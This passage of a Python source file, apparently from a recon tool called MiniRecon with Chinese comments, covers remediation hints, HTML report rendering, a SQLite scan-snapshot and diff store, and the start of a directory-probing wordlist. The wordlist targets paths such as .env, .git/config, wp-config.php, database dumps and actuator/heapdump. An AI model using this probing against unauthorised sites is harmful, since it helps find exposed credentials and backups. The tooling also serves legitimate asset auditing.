    ("leak", "密钥移到环境变量或密钥管理，清掉页面注释里的口令", "leak"),
    ("dir-found", "删掉备份 / 调试入口，或加鉴权与访问控制", "dirb"),
    ("tls", "升级到 TLS 1.2+，禁用弱套件与老协议", "tlsconf"),
    ("cors", "Origin 白名单，不要回显任意来源", "cors"),
    ("open-port", "关掉不需要的端口，防火墙只放行必要来源", "scan"),
    ("missing-headers", "补 CSP / X-Frame-Options / X-Content-Type-Options", "head"),
    ("subdomain", "下线不用的子域；内部系统加访问控制", "subdomain"),
    ("banner", "隐藏版本号 / 关闭 banner", "banner"),
    ("redirect", "跳转目标做白名单，不接收外部地址", "redirect"),
]


def _fix_hints(findings: list, target: str) -> list:
    """按发现类型汇总修复建议与复现命令（同一条只出一次）。"""
    kind = "batch" if target.endswith(" 个目标") else ""
    hints, seen = [], set()
    for finding in findings:
        ftype = str(finding.get("type") or "")
        for prefix, fix, cmd in _FIX_RULES:
            if ftype.startswith(prefix):
                if prefix in seen:
                    break
                seen.add(prefix)
                shown = "<目标>" if kind else target
                hints.append((ftype, fix, f"python3 minirecon.py {cmd} {shown}"))
                break
    return hints


def render_html_report(payload: dict, lang: str | None = None) -> str:
    lang = (lang or LANG) if (lang or LANG) in _I18N else "zh"
    t = _I18N[lang]
    findings = _i18n.localize_findings(payload.get("findings") or [], lang)
    counts = {key: 0 for key in _SEV_ORDER}
    for finding in findings:
        severity = str(finding.get("severity") or "info").lower()
        counts[severity if severity in counts else "info"] += 1
    chips = "".join(
        f'<span class="chip chip-{key}">{t["sev"][key]} <b>{counts[key]}</b></span>'
        for key in _SEV_ORDER if counts[key]
    ) or f'<span class="chip chip-info">{t["none"]}</span>'

    cards = []
    for index, finding in enumerate(findings, 1):
        severity = str(finding.get("severity") or "info").lower()
        if severity not in _SEV_ORDER:
            severity = "info"
        title = finding.get("title") or finding.get("type") or "发现"
        detail = str(finding.get("detail") or "")
        if detail.strip().lower() in ("unknown", "none", "n/a", "null"):
            detail = ""
        extras = [
            (key, value) for key, value in finding.items()
            if key not in ("type", "severity", "title", "detail")
        ]
        rows = "".join(
            f'<tr><th>{_esc(key)}</th><td>{_esc(value)}</td></tr>' for key, value in extras
        )
        cards.append(
            f'<div class="card sev-{severity}">'
            f'<h3>{index}. {_esc(title)}'
            f' <span class="tag tag-{severity}">{t["sev"][severity]}</span></h3>'
            + (f"<p>{_esc(detail)}</p>" if detail else "")
            + (f'<table class="kv">{rows}</table>' if rows else "")
            + "</div>"
        )

    kind = payload.get("kind", "report")
    target = str(payload.get("target") or "")
    hints = _fix_hints(findings, target)
    if hints:
        rows = "".join(
            f"<tr><td>{_esc(fix)}</td><td><code>{_esc(cmd)}</code></td></tr>"
            for _type, fix, cmd in hints
        )
        fix_section = (
            '<section class="fixes"><h2>修复清单</h2>'
            '<table class="fix"><tr><th>怎么修</th><th>复现</th></tr>'
            + rows + "</table></section>"
        )
    else:
        fix_section = ""
    meta = payload.get("meta") or {}
    assessment = meta.get("assessment") or {}
    assessment_section = ""
    if assessment.get("targets"):
        total = sum(counts.values()) or 1
        bar = "".join(
            f'<span class="seg seg-{key}" style="width:{counts[key] / total * 100:.1f}%" '
            f'title="{t["sev"][key]} {counts[key]}"></span>'
            for key in _SEV_ORDER if counts[key]
        )
        rows = "".join(
            "<tr>"
            f'<td><code>{_esc(row.get("target", ""))}</code></td>'
            + "".join(
                f'<td class="num">{row.get(key, 0) or ""}</td>'
                for key in ("high", "medium", "low", "info")
            )
            + f'<td class="num">{_esc(row.get("findings", 0))}</td>'
            f'<td class="num">{_esc(row.get("seconds", 0))}s</td>'
            f'<td>{_esc(row.get("changes") or "—")}</td>'
            "</tr>"
            for row in assessment["targets"]
        )
        assessment_section = (
            f'<section class="assess"><h2>{t["targets"]}</h2>'
            f'<div class="dist">{bar}</div>'
            '<table class="ttable">'
            f'<tr><th>{t["target"]}</th><th>{t["sev"]["high"]}</th><th>{t["sev"]["medium"]}</th>'
            f'<th>{t["sev"]["low"]}</th><th>{t["sev"]["info"]}</th><th>{t["findings"]}</th>'
            f'<th>{t["spent"]}</th><th>{t["changes"]}</th></tr>'
            + rows + "</table></section>"
        )
    meta_rows = "".join(
        f"<div><span>{_esc(key)}</span><b>{_esc(' / '.join(map(str, value)) if isinstance(value, list) else value)}</b></div>"
        for key, value in meta.items()
        if key != "timeline" and isinstance(value, (str, int, float, list))
    )
    timeline = meta.get("timeline") or []
    if isinstance(timeline, list) and timeline:
        rows = "".join(
            f'<div class="tl-row"><span class="t">+{item.get("at", 0)}s</span>'
            f'<b>{_esc(_i18n.tr(str(item.get("label") or ""), lang) if lang == "en" else item.get("label") or "")}</b>'
            f'<i>{_esc(item.get("count", 0))} 条 · {_esc(item.get("seconds", 0))}s'
            f'{(" · 跳过：" + _esc(item.get("skipped") or "")) if item.get("skipped") else ""}</i></div>'
            for item in timeline[:20]
        )
        timeline_section = (
            '<section class="timeline"><h2>体检时间线</h2>' + rows + "</section>"
        )
    else:
        timeline_section = ""
    return f"""<!doctype html>
<html lang="zh-CN">
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>MiniRecon {_esc(kind)} {"Report" if lang == "en" else "报告"} · {_esc(payload.get('target', ''))}</title>
<style>
  :root {{ --ink:#101828; --muted:#667085; --line:#eaecf0; --bg:#f8fafc; }}
  * {{ box-sizing:border-box; }}
  body {{ margin:0; background:var(--bg); color:var(--ink);
         font:15px/1.7 -apple-system,"PingFang SC","Segoe UI",Roboto,sans-serif; }}
  .wrap {{ max-width:880px; margin:0 auto; padding:44px 24px 56px; }}
  header {{ display:flex; align-items:center; gap:14px; }}
  .mark {{ width:42px; height:42px; border-radius:12px; background:#0b0f14;
           color:#6ee7b7; font:600 20px/42px ui-monospace,Menlo,monospace;
           text-align:center; }}
  h1 {{ font-size:22px; margin:0; }}
  .sub {{ color:var(--muted); font-size:13px; }}
  .chips {{ display:flex; flex-wrap:wrap; gap:8px; margin:26px 0 22px; }}
  .chip {{ font-size:13px; padding:4px 11px; border-radius:999px;
           border:1px solid var(--line); background:#fff; }}
  .chip-high {{ border-color:#fecdca; background:#fef3f2; color:#b42318; }}
  .chip-medium {{ border-color:#fedf89; background:#fffaeb; color:#b54708; }}
  .chip-low {{ border-color:#b2ddff; background:#eff8ff; color:#175cd3; }}
  .chip-info {{ color:#475467; }}
  .meta {{ display:grid; grid-template-columns:repeat(auto-fit,minmax(180px,1fr));
           gap:10px; margin-bottom:26px; }}
  .meta div {{ background:#fff; border:1px solid var(--line); border-radius:10px;
               padding:9px 14px; }}
  .meta span {{ display:block; color:var(--muted); font-size:12px; }}
  .meta b {{ font-size:14px; font-weight:600; word-break:break-all; }}
  .card {{ background:#fff; border:1px solid var(--line); border-left:4px solid var(--line);
           border-radius:12px; padding:14px 18px; margin-bottom:12px; }}
  .card.sev-high {{ border-left-color:#b42318; }}
  .card.sev-medium {{ border-left-color:#b54708; }}
  .card.sev-low {{ border-left-color:#175cd3; }}
  .card.sev-info {{ border-left-color:#98a2b3; }}
  .card h3 {{ margin:0; font-size:15px; font-weight:600; }}
  .card p {{ margin:6px 0 0; color:#344054; font-size:14px; }}
  .tag {{ font-size:12px; font-weight:500; padding:1px 8px; border-radius:999px;
          vertical-align:1px; }}
  .tag-high {{ background:#fef3f2; color:#b42318; }}
  .tag-medium {{ background:#fffaeb; color:#b54708; }}
  .tag-low {{ background:#eff8ff; color:#175cd3; }}
  .tag-info {{ background:#f8fafc; color:#475467; }}
  table.kv {{ width:100%; border-collapse:collapse; margin-top:10px; font-size:13px; }}
  table.kv th {{ width:38%; text-align:left; color:var(--muted); font-weight:500;
                 padding:4px 10px 4px 0; vertical-align:top; }}
  table.kv td {{ padding:4px 0; border-bottom:1px solid #f2f4f7;
                 word-break:break-all; font-family:ui-monospace,Menlo,monospace; }}
  .assess {{ margin-top:26px; }}
  .assess h2 {{ font-size:15px; margin:0 0 10px; }}
  .dist {{ display:flex; height:10px; border-radius:6px; overflow:hidden; margin-bottom:12px; background:#eef2f0; }}
  .seg-high {{ background:#d92d20; }} .seg-medium {{ background:#f79009; }}
  .seg-low {{ background:#2e90fa; }} .seg-info {{ background:#98a2b3; }}
  .ttable {{ width:100%; border-collapse:collapse; font-size:13px; }}
  .ttable th {{ text-align:left; color:#667085; font-weight:600; padding:8px 10px; border-bottom:1px solid #eaecf0; }}
  .ttable td {{ padding:8px 10px; border-bottom:1px solid #f2f4f7; vertical-align:top; }}
  .ttable td.num {{ text-align:right; font-variant-numeric:tabular-nums; }}
  .ttable code {{ font-size:12px; }}
  .timeline {{ margin-top:26px; }}
  .timeline h2 {{ font-size:15px; margin:0 0 10px; }}
  .tl-row {{ display:flex; gap:12px; align-items:baseline; padding:7px 12px;
             background:#fff; border:1px solid var(--line); border-radius:8px;
             margin-bottom:6px; font-size:13.5px; }}
  .tl-row .t {{ color:var(--muted); font-family:ui-monospace,Menlo,monospace; min-width:52px; }}
  .tl-row b {{ font-weight:600; min-width:110px; }}
  .tl-row i {{ color:var(--muted); font-style:normal; }}
  .fixes {{ margin-top:26px; }}
  .fixes h2 {{ font-size:15px; margin:0 0 10px; }}
  table.fix {{ width:100%; border-collapse:collapse; font-size:13.5px; background:#fff;
               border:1px solid var(--line); border-radius:10px; overflow:hidden; }}
  table.fix th {{ text-align:left; color:var(--muted); font-weight:500; padding:8px 14px;
                  background:#f9fafb; border-bottom:1px solid var(--line); }}
  table.fix td {{ padding:8px 14px; border-bottom:1px solid #f2f4f7; vertical-align:top; }}
  table.fix code {{ font-family:ui-monospace,Menlo,monospace; font-size:12.5px;
                    word-break:break-all; }}
  footer {{ margin-top:34px; padding-top:14px; border-top:1px solid var(--line);
            color:var(--muted); font-size:12px; }}
  @media print {{ body {{ background:#fff; }} .card {{ break-inside:avoid; }} }}
</style>
<div class="wrap">
  <header>
    <div class="mark">M</div>
    <div>
      <h1>{t["title"]}</h1>
      <div class="sub">{_esc(kind)} · v{_esc(payload.get('version', ''))} · {_when(payload.get('time'))}</div>
    </div>
  </header>
  <div class="chips">{chips}<span class="chip">{t["count"].format(n=len(findings))}</span></div>
  <div class="meta">
    <div><span>{t["target"]}</span><b>{_esc(payload.get('target', ''))}</b></div>
    <div><span>{t["kind"]}</span><b>{_esc(kind)}</b></div>
    <div><span>{t["time"]}</span><b>{_when(payload.get('time'))}</b></div>
    {meta_rows}
  </div>
  {''.join(cards) or f'<div class="card"><h3>{t["none"]}</h3><p>{t["none_detail"]}</p></div>'}
  {assessment_section}
  {timeline_section}
  {fix_section}
  <footer>
    {t["byline"].format(v=_esc(payload.get('version', '')))}<br>
    {t["note"]}
  </footer>
</div>
</html>
"""


def write_html_report(json_path: Path, lang: str | None = None) -> Path:
    payload = json.loads(json_path.read_text(encoding="utf-8"))
    html_path = json_path.with_suffix(".html")
    html_path.write_text(render_html_report(payload, lang), encoding="utf-8")
    return html_path


def cmd_report(args) -> None:
    if args.all:
        targets = sorted(REPORT_DIR.glob("*.json"))
    elif args.path:
        targets = [Path(args.path)]
    else:
        reports = sorted(REPORT_DIR.glob("*.json"))
        if not reports:
            print("reports/ 里还没有报告，先跑一个模块（例如 scan / leak / expose）。", file=sys.stderr)
            raise SystemExit(1)
        targets = [reports[-1]]
    if not targets:
        print("没有可渲染的报告。", file=sys.stderr)
        raise SystemExit(1)
    last = None
    for json_path in targets:
        if not json_path.exists():
            print(f"找不到报告：{json_path}", file=sys.stderr)
            raise SystemExit(1)
        last = write_html_report(json_path, args.lang)
        _out(f"HTML 报告  {last}")
    if args.open and last is not None and platform.system() == "Darwin":
        subprocess.run(["open", str(last)], check=False)


# ---------------------------------------------------------------- 资产库：快照 + 变更 diff
#
# 每次 scan / banner / expose 跑完，把「这次看到了什么」存成一张快照（本地 SQLite）。
# 同一个目标再扫一次，就能比出三件事：新开了什么、关了什么、什么变了（banner / 版本）。
# 和项目其他部分一样只用标准库 —— 一个文件、零依赖，是这套东西的底线。
#
# 三个设计取舍：
#   1. 观测统一成 (kind, key, value) 三元组，不为每类数据建表：以后加模块不用改 schema。
#   2. 内容与上一张快照完全相同就不重复落库，只刷新 last_seen：天天扫同一台机器不会把库撑爆。
#   3. 只存「结果」（端口、banner、指纹），不存请求/响应原文；报告仍然走 reports/。

ASSETS_DB = Path(os.environ.get("MINIRECON_ASSETS_DB") or (BASE_DIR / "cache" / "assets.db"))
ASSETS_KEEP = 200  # 每个目标最多保留的快照张数，防止天天扫把库撑大

ASSETS_SCHEMA = """
CREATE TABLE IF NOT EXISTS hosts (
    host TEXT PRIMARY KEY,
    first_seen TEXT NOT NULL,
    last_seen TEXT NOT NULL,
    snapshots INTEGER NOT NULL DEFAULT 0
);
CREATE TABLE IF NOT EXISTS snapshots (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    host TEXT NOT NULL,
    source TEXT NOT NULL,
    created_at TEXT NOT NULL,
    fingerprint TEXT NOT NULL
);
CREATE INDEX IF NOT EXISTS snapshots_host ON snapshots(host, id DESC);
CREATE TABLE IF NOT EXISTS observations (
    snapshot_id INTEGER NOT NULL,
    kind TEXT NOT NULL,
    key TEXT NOT NULL,
    value TEXT NOT NULL,
    PRIMARY KEY (snapshot_id, kind, key)
);
"""

ASSETS_KIND_LABEL = {
    "port": "端口", "banner": "Banner", "tls": "证书", "http": "HTTP",
    "hostname": "主机名", "cpe": "指纹", "vuln": "CVE",
}


def assets_conn() -> sqlite3.Connection:
    ASSETS_DB.parent.mkdir(parents=True, exist_ok=True)
    conn = sqlite3.connect(str(ASSETS_DB))
    conn.row_factory = sqlite3.Row
    conn.executescript(ASSETS_SCHEMA)
    return conn


def _assets_clean(observations) -> list:
    """统一清洗：去空 key、压平换行、限长、去重排序。"""
    clean = []
    for kind, key, value in observations:
        key = str(key).strip()
        if not key:
            continue
        text = re.sub(r"\s+", " ", str(value or "")).strip()[:200]
        clean.append((str(kind).strip() or "other", key, text))
    return sorted(set(clean))


def assets_record(host: str, source: str, observations, conn=None) -> dict:
    """把一次观测存成快照；每个目标自动只保留最近 ASSETS_KEEP 张。"""
    host = _clean_host(host)
    obs = _assets_clean(observations)
    own = conn is None
    conn = conn or assets_conn()
    try:
        now = datetime.now().isoformat(timespec="seconds")
        fingerprint = hashlib.sha256(
            json.dumps(obs, ensure_ascii=False, sort_keys=True).encode()
        ).hexdigest()
        last = conn.execute(
            "SELECT fingerprint FROM snapshots WHERE host = ? ORDER BY id DESC LIMIT 1",
            (host,),
        ).fetchone()
        unchanged = last is not None and last["fingerprint"] == fingerprint
        conn.execute(
            """INSERT INTO hosts (host, first_seen, last_seen, snapshots) VALUES (?, ?, ?, 0)
               ON CONFLICT(host) DO UPDATE SET last_seen = excluded.last_seen""",
            (host, now, now),
        )
        cur = conn.execute(
            "INSERT INTO snapshots (host, source, created_at, fingerprint) VALUES (?, ?, ?, ?)",
            (host, source, now, fingerprint),
        )
        snapshot_id = cur.lastrowid
        conn.executemany(
            "INSERT OR REPLACE INTO observations (snapshot_id, kind, key, value) VALUES (?, ?, ?, ?)",
            [(snapshot_id, kind, key, value) for kind, key, value in obs],
        )
        conn.execute("UPDATE hosts SET snapshots = snapshots + 1 WHERE host = ?", (host,))
        stale = [row["id"] for row in conn.execute(
            "SELECT id FROM snapshots WHERE host = ? ORDER BY id DESC LIMIT -1 OFFSET ?",
            (host, ASSETS_KEEP))]
        for old_id in stale:
            conn.execute("DELETE FROM observations WHERE snapshot_id = ?", (old_id,))
            conn.execute("DELETE FROM snapshots WHERE id = ?", (old_id,))
        if stale:
            conn.execute("UPDATE hosts SET snapshots = ? WHERE host = ?", (ASSETS_KEEP, host))
        conn.commit()
        return {"recorded": True, "unchanged": unchanged, "host": host,
                "snapshot": snapshot_id, "observations": len(obs), "source": source}
    finally:
        if own:
            conn.close()


def assets_overview(limit: int = 40) -> dict:
    """跨目标的资产总览：每台主机最新快照里的端口/服务分布。"""
    conn = assets_conn()
    try:
        host_count = conn.execute("SELECT COUNT(*) FROM hosts").fetchone()[0]
        snapshot_count = conn.execute("SELECT COUNT(*) FROM snapshots").fetchone()[0]
        observation_count = conn.execute("SELECT COUNT(*) FROM observations").fetchone()[0]
        latest = {
            row["host"]: (row["sid"], row["last_seen"])
            for row in conn.execute(
                """SELECT h.host AS host, h.last_seen AS last_seen,
                          (SELECT MAX(id) FROM snapshots s WHERE s.host = h.host) AS sid
                   FROM hosts h ORDER BY h.last_seen DESC LIMIT ?""", (limit,)
            )
        }
        port_stats: dict = {}
        service_stats: dict = {}
        rows = []
        for host, (snapshot_id, last_seen) in latest.items():
            ports = []
            if snapshot_id:
                for record in conn.execute(
                    "SELECT key, value FROM observations WHERE snapshot_id = ? AND kind = 'port'",
                    (snapshot_id,),
                ):
                    try:
                        port = int(record["key"])
                    except (TypeError, ValueError):
                        continue
                    service = (record["value"] or "unknown").strip() or "unknown"
                    ports.append(port)
                    port_stats.setdefault(port, {"port": port, "service": service, "hosts": 0})
                    port_stats[port]["hosts"] += 1
                    service_stats[service] = service_stats.get(service, 0) + 1
            ports.sort()
            rows.append({"host": host, "ports": ports, "count": len(ports),
                         "last_seen": last_seen})
        top_ports = sorted(port_stats.values(), key=lambda item: (-item["hosts"], item["port"]))[:15]
        top_services = sorted(
            ({"service": name, "count": count} for name, count in service_stats.items()),
            key=lambda item: (-item["count"], item["service"]),
        )[:10]
        return {
            "totals": {"hosts": host_count, "snapshots": snapshot_count,
                       "observations": observation_count},
            "rows": rows,
            "top_ports": top_ports,
            "top_services": top_services,
            "generated_at": datetime.now().isoformat(timespec="seconds"),
        }
    finally:
        conn.close()


def assets_hosts(limit: int = 50) -> list:
    conn = assets_conn()
    try:
        rows = conn.execute(
            """SELECT h.host, h.snapshots, h.first_seen, h.last_seen,
                      (SELECT COUNT(*) FROM observations o
                        WHERE o.snapshot_id = (SELECT id FROM snapshots s2
                                                WHERE s2.host = h.host ORDER BY id DESC LIMIT 1)) AS latest
               FROM hosts h ORDER BY h.last_seen DESC LIMIT ?""",
            (limit,),
        ).fetchall()
        return [dict(row) for row in rows]
    finally:
        conn.close()


def assets_history(host: str, limit: int = 10) -> list:
    host = _clean_host(host)
    conn = assets_conn()
    try:
        rows = conn.execute(
            """SELECT s.id, s.source, s.created_at,
                      (SELECT COUNT(*) FROM observations o WHERE o.snapshot_id = s.id) AS observations
               FROM snapshots s WHERE s.host = ? ORDER BY s.id DESC LIMIT ?""",
            (host, limit),
        ).fetchall()
        return [dict(row) for row in rows]
    finally:
        conn.close()


def _assets_load(conn, snapshot_id: int) -> dict:
    rows = conn.execute(
        "SELECT kind, key, value FROM observations WHERE snapshot_id = ?", (snapshot_id,)
    ).fetchall()
    return {(row["kind"], row["key"]): row["value"] for row in rows}


def assets_diff(host: str, source: str | None = None) -> dict:
    """最近两张同来源快照的差异；少于两张时返回提示而不是报错。

    只比同一来源（scan 和 scan 比、banner 和 banner 比）：拿 scan 去比 banner，
    端口集合天然不同，会制造一整屏假变更。
    """
    host = _clean_host(host)
    conn = assets_conn()
    try:
        latest = conn.execute(
            "SELECT source FROM snapshots WHERE host = ? ORDER BY id DESC LIMIT 1", (host,)
        ).fetchone()
        if latest is None:
            return {"ok": True, "host": host, "snapshots": 0,
                    "note": "这个目标还没有快照：先跑一次 scan / banner / expose。"}
        target_source = source or latest["source"]
        rows = conn.execute(
            "SELECT id, source, created_at FROM snapshots WHERE host = ? AND source = ? "
            "ORDER BY id DESC LIMIT 2",
            (host, target_source),
        ).fetchall()
        if len(rows) == 1:
            return {"ok": True, "host": host, "snapshots": 1, "source": target_source,
                    "note": f"「{target_source}」只有一张快照，同来源再跑一次才能比对。"}
        new, old = rows[0], rows[1]
        after, before = _assets_load(conn, new["id"]), _assets_load(conn, old["id"])
        order = {"port": 0, "banner": 1, "http": 2, "tls": 3, "hostname": 4, "cpe": 5, "vuln": 6}

        def sort_key(item):
            kind, key = item[0], item[1]
            try:
                num = int(key)
            except ValueError:
                num = 0
            return (order.get(kind, 9), kind, (0, num) if num else (1, key))

        added = [
            {"kind": kind, "key": key, "value": value}
            for (kind, key), value in after.items() if (kind, key) not in before
        ]
        removed = [
            {"kind": kind, "key": key, "value": value}
            for (kind, key), value in before.items() if (kind, key) not in after
        ]
        changed = [
            {"kind": kind, "key": key, "before": before[(kind, key)], "after": value}
            for (kind, key), value in after.items()
            if (kind, key) in before and before[(kind, key)] != value
        ]
        added.sort(key=lambda item: sort_key((item["kind"], item["key"])))
        removed.sort(key=lambda item: sort_key((item["kind"], item["key"])))
        changed.sort(key=lambda item: sort_key((item["kind"], item["key"])))
        return {
            "ok": True, "host": host, "snapshots": 2, "source": target_source,
            "before": {"id": old["id"], "source": old["source"], "at": old["created_at"]},
            "after": {"id": new["id"], "source": new["source"], "at": new["created_at"]},
            "added": added, "removed": removed, "changed": changed,
            "summary": f"+{len(added)} 新增 / -{len(removed)} 消失 / ~{len(changed)} 变化",
        }
    finally:
        conn.close()


def assets_search(keyword: str, limit: int = 30) -> list:
    """跨目标搜索观测（端口、服务、banner、title…），取每个目标的最新快照。"""
    keyword = (keyword or "").strip()
    if not keyword:
        return []
    like = f"%{keyword}%"
    conn = assets_conn()
    try:
        rows = conn.execute(
            """SELECT h.host, o.kind, o.key, o.value, MAX(s.created_at) AS created_at
               FROM observations o
               JOIN snapshots s ON s.id = o.snapshot_id
               JOIN hosts h ON h.host = s.host
               WHERE o.key LIKE ? OR o.value LIKE ? OR o.kind LIKE ?
               GROUP BY h.host, o.kind, o.key
               ORDER BY MAX(s.id) DESC LIMIT ?""",
            (like, like, like, limit),
        ).fetchall()
        return [dict(row) for row in rows]
    finally:
        conn.close()


def assets_trend(host: str, limit: int = 8) -> list:
    """最近若干张快照的逐次变化：返回 [{at, source, added, removed, changed}]。"""
    host = _clean_host(host)
    conn = assets_conn()
    try:
        rows = conn.execute(
            """SELECT id, source, created_at FROM snapshots WHERE host = ?
               ORDER BY id DESC LIMIT ?""", (host, limit),
        ).fetchall()
        rows = list(reversed(rows))
        trend, previous = [], None
        for row in rows:
            current = _assets_load(conn, row["id"])
            if previous is not None:
                added = len(set(current) - set(previous))
                removed = len(set(previous) - set(current))
                changed = sum(1 for key in set(current) & set(previous)
                              if current[key] != previous[key])
                trend.append({"at": row["created_at"], "source": row["source"],
                              "added": added, "removed": removed, "changed": changed})
            previous = current
        return trend
    finally:
        conn.close()


def assets_prune(keep: int = 20, host: str | None = None) -> int:
    """每个目标只保留最近 keep 张快照，返回删除张数。"""
    conn = assets_conn()
    removed = 0
    try:
        hosts = [row["host"] for row in conn.execute("SELECT host FROM hosts")]
        if host:
            hosts = [h for h in hosts if h == _clean_host(host)]
        for target in hosts:
            ids = [row["id"] for row in conn.execute(
                "SELECT id FROM snapshots WHERE host = ? ORDER BY id DESC", (target,))]
            for old_id in ids[keep:]:
                conn.execute("DELETE FROM observations WHERE snapshot_id = ?", (old_id,))
                conn.execute("DELETE FROM snapshots WHERE id = ?", (old_id,))
                removed += 1
            conn.execute("UPDATE hosts SET snapshots = ? WHERE host = ?",
                         (min(len(ids), keep), target))
        conn.commit()
        return removed
    finally:
        conn.close()


def _assets_auto(host: str, source: str, observations) -> None:
    """扫描后自动入库；资产库出错绝不能影响本次扫描。"""
    try:
        result = assets_record(host, source, observations)
    except (OSError, sqlite3.Error) as exc:
        warn(f"资产库写入失败（忽略）：{exc}")
        return
    if result.get("unchanged"):
        info(f"资产库：与上次一致（快照 #{result['snapshot']}，{result['observations']} 条观测）")
    else:
        info(f"资产库：快照 #{result['snapshot']}（{result['observations']} 条观测，来源 {source}）")


def cmd_assets(args) -> None:
    action = getattr(args, "action", None)
    if action == "overview":
        overview = assets_overview(getattr(args, "limit", 40))
        totals = overview["totals"]
        _out(f"资产总览  主机 {totals['hosts']} · 快照 {totals['snapshots']} · 观测 {totals['observations']}")
        if not overview["rows"]:
            _out("资产库还是空的。跑一次 scan / banner / expose，观测会自动入库。")
            return
        _out("")
        _out(f"  {'端口':<8}{'服务':<14}主机数")
        for item in overview["top_ports"]:
            _out(f"  {item['port']:<8}{item['service']:<14}{item['hosts']}")
        _out("")
        _out(f"  {'目标':<30}{'开放端口':>6}  端口列表")
        for row in overview["rows"]:
            ports = ", ".join(str(port) for port in row["ports"]) or "—"
            _out(f"  {row['host']:<30}{row['count']:>6}  {ports}")
        return

    if action == "list":
        rows = assets_hosts(args.limit)
        if not rows:
            _out("资产库还是空的。跑一次 scan / banner / expose，观测会自动入库。")
            return
        _out(f"{'目标':<30}{'快照':>4}  {'最近观测':>6}  {'最后活动'}")
        for row in rows:
            _out(f"{row['host']:<30}{row['snapshots']:>4}  {row['latest']:>6}  {row['last_seen']}")
        return

    if action == "search":
        rows = assets_search(args.keyword, getattr(args, "limit", 30))
        if not rows:
            _out(f"没有匹配「{args.keyword}」的观测。")
            return
        _out(f"{'目标':<28}{'类型':<8}{'键':<18}{'值'}")
        for row in rows:
            _out(f"{row['host']:<28}{row['kind']:<8}{row['key']:<18}{row['value'][:70]}")
        return

    if action == "trend":
        rows = assets_trend(args.host, getattr(args, "limit", 8))
        if not rows:
            warn(f"{args.host} 的快照还不够比趋势（至少两张）。")
            return
        _out(f"资产趋势  {args.host}（最近 {len(rows)} 次变化）")
        _out(f"  {'时间':<21}{'来源':<8}{'新增':>4}{'消失':>5}{'变化':>5}")
        for row in rows:
            _out(f"  {row['at']:<21}{row['source']:<8}{row['added']:>4}{row['removed']:>5}{row['changed']:>5}")
        return

    if action == "show":
        rows = assets_history(args.host, args.limit)
        if not rows:
            warn(f"没有 {args.host} 的快照记录。")
            return
        _out(f"资产历史  {args.host}")
        for row in rows:
            _out(f"  #{row['id']:<5}{row['created_at']}  {row['source']:<8}{row['observations']:>4} 条观测")
        return

    if action == "diff":
        report = assets_diff(args.host, getattr(args, "source", None))
        if args.json:
            print(json.dumps(report, ensure_ascii=False, indent=2))
            return
        if report["snapshots"] < 2:
            _out(report["note"])
            return
        _out(f"资产变更  {report['host']}（{report.get('source', '')}）")
        _out(f"  上次  #{report['before']['id']}  {report['before']['at']}  ({report['before']['source']})")
        _out(f"  本次  #{report['after']['id']}  {report['after']['at']}  ({report['after']['source']})")
        _out(f"  {report['summary']}")
        for item in report["added"]:
            _out(f"  + {ASSETS_KIND_LABEL.get(item['kind'], item['kind'])} {item['key']}  {item['value']}")
        for item in report["removed"]:
            _out(f"  - {ASSETS_KIND_LABEL.get(item['kind'], item['kind'])} {item['key']}  {item['value']}")
        for item in report["changed"]:
            _out(f"  ~ {ASSETS_KIND_LABEL.get(item['kind'], item['kind'])} {item['key']}  "
                 f"{item['before'] or '(空)'} → {item['after'] or '(空)'}")
        if not (report["added"] or report["removed"] or report["changed"]):
            _out("  两次快照完全一致。")
        return

    if action == "prune":
        removed = assets_prune(args.keep, args.host)
        ok(f"清理完成：删除 {removed} 张旧快照（每个目标保留最近 {args.keep} 张）。")
        return

    warn("用法：assets list | show <host> | diff <host> | prune")


# ---------------------------------------------------------------- Web 探测 / 小工具

_DIR_WORDLIST_INLINE = [
    # 后台 / 管理入口
    "admin", "admin/", "admin/login", "administrator", "manage", "management", "console",
    "dashboard", "login", "signin", "sign-in", "auth", "sso", "portal", "panel", "cpanel",
    "wp-admin", "wp-login.php", "user/login", "users", "account", "settings", "system",
    # 常见框架 / 中间件暴露面
    "actuator", "actuator/env", "actuator/heapdump", "actuator/mappings", "actuator/health",
    "swagger-ui.html", "swagger.json", "swagger-ui/", "api-docs", "v2/api-docs",
    "v3/api-docs", "openapi.json", "graphql", "graphiql", "druid/index.html",
    "solr/", "jenkins", "jenkins/login", "hudson", "nacos", "eureka", "consul",
    "prometheus", "grafana", "kibana", "elasticsearch", "_cat/indices",
    # 配置 / 密钥 / 备份
    "config", "config.php", "config.json", "config.yml", "config.yaml", "config.js",
    "configuration.php", "settings.py", "settings.php", ".env", ".env.local", ".env.bak",
    ".env.production", ".git/HEAD", ".git/config", ".git/index", ".svn/entries",
    ".hg/", ".DS_Store", "backup", "backup.zip", "backup.tar.gz", "backup.sql", "backup.rar",
    "db.sql", "dump.sql", "database.sql", "data.sql", "www.zip", "wwwroot.zip",
    "site.zip", "web.zip", "source.zip", "src.zip", "web.config", "wp-config.php",
    "composer.json", "package.json", "yarn.lock", "docker-compose.yml", "Dockerfile",
    # 信息文件
    "robots.txt", "sitemap.xml", "sitemap_index.xml", "crossdomain.xml", "security.txt",
    ".well-known/security.txt", "humans.txt", "readme.md", "README.md", "LICENSE",
    "CHANGELOG.md", "phpinfo.php", "info.php", "test.php", "server-status", "server-info",
    "status", "health", "healthz", "metrics", "debug", "trace", "logs", "log.txt",
    "error.log", "access.log", "debug.log", "console.log", "php_error.log",
    # 上传 / 文件
    "uploads", "upload", "files", "file", "download", "downloads", "media", "attachments",
    "tmp", "temp", "cache", "data", "assets", "static", "public", "images", "img", "css", "js",
    # 常见业务 / 目录
    "api", "api/v1", "api/v2", "api/v3", "api/health", "api/users", "api/admin", "api/login",
    "rest", "rpc", "soap", "ws", "websocket", "docs", "doc", "wiki", "help", "support",
    "test", "tests", "dev", "develop", "staging", "stage", "uat", "pre", "preview", "demo",
    "old", "new", "bak", "backup_old", "tmp_old", "v1", "v2", "internal", "intranet",
    "private", "secure", "payment", "pay", "order", "orders", "cart", "checkout",
    "user", "member", "members", "profile", "search", "query", "report", "reports",
    "export", "import", "sync", "task", "tasks", "job", "jobs", "cron", "schedule",
    "mail", "email", "webmail", "smtp", "ftp", "sftp", "ssh", "vpn", "proxy",
    "monitor", "monitoring", "nagios", "zabbix", "sentry", "jaeger", "zipkin",
    "k8s", "kubernetes", "rancher", "portainer", "docker", "registry", "harbor",
    "nexus", "artifactory", "maven", "npm", "pypi", "repo", "repository", "gitlab",
    "gitea", "gogs", "bitbucket", "svn", "cvs",
